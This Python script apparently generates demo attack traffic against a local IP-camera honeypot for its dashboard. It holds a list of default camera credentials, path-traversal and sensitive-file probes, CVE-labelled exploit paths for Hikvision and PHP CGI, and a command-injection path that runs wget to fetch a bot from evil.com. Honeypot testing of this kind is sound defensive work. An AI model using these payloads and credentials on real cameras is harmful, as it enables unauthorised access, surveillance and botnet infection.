#!/usr/bin/env python3
"""
HTTP Camera Honeypot Attack Demo
================================
Demonstrates attacks targeting IP cameras and DVRs.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 8080
TARGET_HOST = "localhost"

# IP Camera default credentials
CAMERA_CREDENTIALS = [
    ("admin", "admin"),
    ("admin", "12345"),
    ("admin", "123456"),
    ("admin", ""),
    ("admin", "password"),
    ("admin", "pass"),
    ("root", "root"),
    ("root", "pass"),
    ("user", "user"),
    ("default", "default"),
    ("service", "service"),
    ("Admin", "Admin"),
    ("admin", "4321"),
    ("admin", "1111"),
    ("888888", "888888"),
    ("666666", "666666"),
]

# Paths targeted in camera exploits
CAMERA_EXPLOIT_PATHS = [
    "/cgi-bin/guestimage.html",
    "/cgi-bin/snapshot.cgi",
    "/cgi-bin/viewer/video.jpg",
    "/onvif/device_service",
    "/PSIA/System/configurationData",
    "/sdk",
    "/axis-cgi/admin/param.cgi",
    "/setup.cgi",
    "/config/cam_time.cgi",
    "/cgi-bin/admin/param.cgi",
    "/videostream.cgi",
    "/image.jpg",
    "/mjpg/video.mjpg",
    "/cgi-bin/hi3510/param.cgi",
    "/system.ini",
    "/config.ini",
    "/../../../etc/passwd",
    "/cgi-bin/readfile.cgi?query=ADMINID",
    "/shell?cat%20/etc/passwd",
]

# CVE exploit paths
CVE_EXPLOITS = [
    ("/cgi-bin/nobody/Machine.cgi?action=get_capability", "CVE-2017-7921 - Hikvision Auth Bypass"),
    ("/onvif-http/snapshot?auth=YWRtaW46MTEK", "CVE-2021-36260 - Hikvision Command Injection"),
    ("/?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "CVE-2012-1823 - PHP CGI"),
    ("/cgi-bin/config.cgi?action=set&service=device&path=../../../etc/passwd", "Path Traversal"),
    ("/shell?cd+/tmp;wget+http://evil.com/bot", "Command Injection"),
]

FAKE_IPS = [
    "185.220.101.{}",
    "45.227.253.{}",
    "193.32.162.{}",
    "103.152.118.{}",
    "91.240.118.{}",
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def http_request(port: int, path: str, source_ip: str, method: str = "GET", data: dict = None):
    """Make HTTP request to honeypot."""
    try:
        async with httpx.AsyncClient(timeout=5.0) as client:
            headers = {"X-Forwarded-For": source_ip}
            url = f"http://{TARGET_HOST}:{port}{path}"
            
            if method == "POST":
                response = await client.post(url, data=data, headers=headers, follow_redirects=False)
            else:
                response = await client.get(url, headers=headers)
            return response.status_code
    except:
        return None


async def demo_camera_login(port: int, count: int = 10):
    """Demonstrate camera login brute force."""
    print(f"\n📹 Camera Login Brute Force Demo (Port {port})")
    print("=" * 50)
    print("Simulating credential stuffing against IP camera...\n")
    
    for i in range(count):
        creds = random.choice(CAMERA_CREDENTIALS)
        source_ip = random_ip()
        
        status_code = await http_request(
            port, "/login", source_ip, "POST",
            {"username": creds[0], "password": creds[1]}
        )
        
        status = "✓" if status_code else "✗"
        print(f"  {status} [{i+1:2d}/{count}] {source_ip:18s} → {creds[0]}:{creds[1]}")
        await asyncio.sleep(random.uniform(0.3, 0.6))
    
    print(f"\n✅ Sent {count} login attempts")


async def demo_path_enumeration(port: int):
    """Demonstrate path/file enumeration."""
    print(f"\n🔍 Camera Path Enumeration Demo (Port {port})")
    print("=" * 50)
    print("Simulating scanner looking for sensitive files...\n")
    
    paths = random.sample(CAMERA_EXPLOIT_PATHS, 10)
    
    for i, path in enumerate(paths):
        source_ip = random_ip()
        status_code = await http_request(port, path, source_ip)
        status = f"{status_code}" if status_code else "ERR"
        print(f"  [{i+1:2d}/{len(paths)}] {source_ip:18s} → {path[:40]}... [{status}]")
        await asyncio.sleep(random.uniform(0.2, 0.4))
    
    print(f"\n✅ Probed {len(paths)} potentially sensitive paths")


async def demo_cve_exploits(port: int):
    """Demonstrate known CVE exploitation attempts."""
    print(f"\n🔓 Camera CVE Exploit Demo (Port {port})")
    print("=" * 50)
    print("Simulating known vulnerability exploitation...\n")
    
    for path, cve_name in CVE_EXPLOITS:
        source_ip = random_ip()
        status_code = await http_request(port, path, source_ip)
        status = f"[{status_code}]" if status_code else "[ERR]"
        print(f"  🎯 {cve_name}")
        print(f"     From: {source_ip}")
        print(f"     Path: {path[:50]}{'...' if len(path) > 50 else ''} {status}\n")
        await asyncio.sleep(random.uniform(0.4, 0.7))
    
    print(f"✅ Attempted {len(CVE_EXPLOITS)} known exploits")


async def demo_video_access(port: int):
    """Demonstrate unauthorized video stream access."""
    print(f"\n🎬 Unauthorized Video Access Demo (Port {port})")
    print("=" * 50)
    print("Simulating attempts to access video streams...\n")
    
    video_paths = [
        "/mjpg/video.mjpg",
        "/video.cgi",
        "/videostream.cgi",
        "/cgi-bin/viewer/video.jpg",
        "/snapshot.jpg",
        "/image.jpg",
        "/live/ch0",
        "/stream/0/video",
    ]
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    for path in video_paths:
        status_code = await http_request(port, path, source_ip)
        status = f"[{status_code}]" if status_code else "[ERR]"
        print(f"  📺 {path:40s} {status}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Attempted to access {len(video_paths)} video endpoints")


async def main():
    parser = argparse.ArgumentParser(description="HTTP Camera Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Camera honeypot port")
    parser.add_argument("--demo", choices=["login", "enum", "cve", "video", "all"],
                        default="all", help="Demo type to run")
    parser.add_argument("--count", type=int, default=10, help="Number of login attempts")
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("       HTTP CAMERA HONEYPOT ATTACK DEMONSTRATION")
    print("=" * 60)
    print(f"Target: http://{TARGET_HOST}:{args.port}")
    print(f"API: {API_URL}")

    if args.demo in ["login", "all"]:
        await demo_camera_login(args.port, args.count)

    if args.demo in ["enum", "all"]:
        await demo_path_enumeration(args.port)

    if args.demo in ["cve", "all"]:
        await demo_cve_exploits(args.port)

    if args.demo in ["video", "all"]:
        await demo_video_access(args.port)

    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
